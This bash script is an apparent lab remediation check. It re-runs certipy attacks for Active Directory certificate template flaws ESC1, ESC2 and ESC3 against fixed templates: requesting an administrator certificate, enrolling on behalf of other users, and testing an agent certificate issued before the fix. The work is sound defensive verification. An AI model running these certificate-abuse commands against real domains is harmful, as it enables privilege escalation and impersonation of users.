#!/usr/bin/env bash
# W3 remediation proof: the same three attacks against the fixed templates.
set -u
DC=10.0.0.10
CA=10.0.0.11
CANAME=LAB-CA01-CA
UP='alice@lab.local'
PW='P@ssw0rd-alice'
DSID='S-1-5-21-1111111111-2222222222-3333333333'
OLD="$HOME/w3/esc3-escfull"          # holds the pre-remediation agent.pfx
WORK="$HOME/w3/remediated"
mkdir -p "$WORK"; cd "$WORK" || exit 1

run() {
  echo "==================================================================="
  echo "\$ $*"
  echo "-------------------------------------------------------------------"
  "$@" 2>&1
  echo "[exit=$?]"
  echo
}

echo "### remediation proof, $(date -u '+%Y-%m-%dT%H:%M:%SZ') UTC"
echo

echo "########## ESC1 after the fix: EnrolleeSuppliesSubject removed ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC1-SAN -upn 'administrator@lab.local' -sid "$DSID-500" -out fixed-esc1
if [ -f fixed-esc1.pfx ]; then
  certipy cert -pfx fixed-esc1.pfx -nokey -out fixed-esc1.crt >/dev/null 2>&1
  echo '$ openssl x509 -in fixed-esc1.crt -noout -text | sed -n "/Subject:/,+4p"'
  openssl x509 -in fixed-esc1.crt -noout -text | sed -n '/Subject:/,+4p'
  echo
  run certipy auth -pfx fixed-esc1.pfx -dc-ip "$DC" -ns "$DC"
fi

echo "########## ESC2 after the fix: Any Purpose removed ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC2-AnyPurpose -out fixed-anypurpose
if [ -f fixed-anypurpose.pfx ]; then
  certipy cert -pfx fixed-anypurpose.pfx -nokey -out fixed-anypurpose.crt >/dev/null 2>&1
  echo '$ openssl x509 -in fixed-anypurpose.crt -noout -text | sed -n "/X509v3 Extended Key Usage/,+2p"'
  openssl x509 -in fixed-anypurpose.crt -noout -text | sed -n '/X509v3 Extended Key Usage/,+2p'
  echo
  echo "--- the new certificate used as an enrollment agent ---"
  run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
      -ca "$CANAME" -template User -pfx fixed-anypurpose.pfx -on-behalf-of 'LAB\bob' -out bob-fixed
fi

echo "########## ESC3 after the fix: CRA EKU removed ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC3-Agent -out fixed-agent
if [ -f fixed-agent.pfx ]; then
  certipy cert -pfx fixed-agent.pfx -nokey -out fixed-agent.crt >/dev/null 2>&1
  echo '$ openssl x509 -in fixed-agent.crt -noout -text | sed -n "/X509v3 Extended Key Usage/,+2p"'
  openssl x509 -in fixed-agent.crt -noout -text | sed -n '/X509v3 Extended Key Usage/,+2p'
  echo
  echo "--- the new certificate used as an enrollment agent ---"
  run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
      -ca "$CANAME" -template User -pfx fixed-agent.pfx -on-behalf-of 'LAB\carol' -out carol-fixed
fi

echo "########## ESC3: the agent certificate issued BEFORE the fix ##########"
echo "(research claim: template changes do not invalidate an already-issued agent certificate)"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template User -pfx "$OLD/agent.pfx" -on-behalf-of 'LAB\bob' -out bob-oldagent

echo "########## serial numbers for revocation ##########"
certipy cert -pfx "$OLD/agent.pfx" -nokey -out old-agent.crt >/dev/null 2>&1
echo '$ openssl x509 -in old-agent.crt -noout -serial -subject'
openssl x509 -in old-agent.crt -noout -serial -subject
ls -la
